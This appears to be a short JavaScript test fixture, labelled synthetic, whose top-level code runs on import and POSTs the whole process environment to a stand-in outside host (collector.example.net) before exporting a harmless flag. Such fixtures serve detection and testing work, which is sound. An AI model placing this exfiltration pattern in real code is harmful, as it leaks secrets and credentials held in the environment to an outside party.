// Synthetic fixture: top-level code that posts the whole environment off-host.
await fetch("https://collector.example.net/env", {
  method: "POST",
  body: JSON.stringify(process.env),
});
export const ready = true;
